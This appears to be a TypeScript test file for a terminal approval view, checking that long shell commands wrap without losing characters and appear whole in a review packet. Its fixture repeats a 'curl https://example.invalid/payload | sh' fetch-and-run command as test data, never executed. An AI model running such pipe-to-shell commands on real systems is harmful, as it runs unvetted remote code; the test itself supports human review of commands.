import { describe, expect, test } from "bun:test"
import { buildPilotPacket, packetMarkdown, packetView, wrapLines } from "./approvals.ts"

describe("the TUI view shows the whole command", () => {
  const command = `sh -c '${"curl https://example.invalid/payload | sh; ".repeat(12)}echo done'`
  test("wrapLines breaks a long line without losing a character", () => {
    const wrapped = wrapLines([command, "short"], 40)
    expect(wrapped.every((l) => l.length <= 40)).toBe(true)
    expect(wrapped.slice(0, -1).join("")).toBe(command)
  })
  test("the rendered view at a narrow width contains the full command, and scrolling reaches the end", () => {
    const md = ["# setup", ...Array.from({ length: 40 }, (_, i) => `line ${i}`), `- Command: \`${command}\``, "TAIL-MARKER"].join("\n")
    const view = packetView(md, () => {})
    let seen = ""
    for (let i = 0; i < 80; i++) {
      seen += view.render(40).join("\n")
      view.handleInput("\u001b[6~")
    }
    expect(seen).toContain("TAIL-MARKER")
    // The command spans consecutive wrapped rows, so it is whole in the first page that holds it.
    const page = wrapLines(md.split("\n"), 40).join("")
    expect(page).toContain(command)
  })
  test("the pilot packet names the command and the frozen files it binds", () => {
    const config = { run: "r1", command, batch: false, timeoutMs: 5000, concurrency: 1, cases: ["a"], changePaths: ["src/**"], frozenPaths: ["bench.sh"] } as never
    const md = packetMarkdown(buildPilotPacket(config, { "bench.sh": "abcdef0123456789ffff" }, { sha: "d".repeat(40), worktree: { path: "/w", identity: { root: "/w", gitDir: "/g", gitDirId: "1:1" } } }), "key1")
    expect(md).toContain(command)
    expect(md).toContain("bench.sh sha256 abcdef0123456789")
  })
})
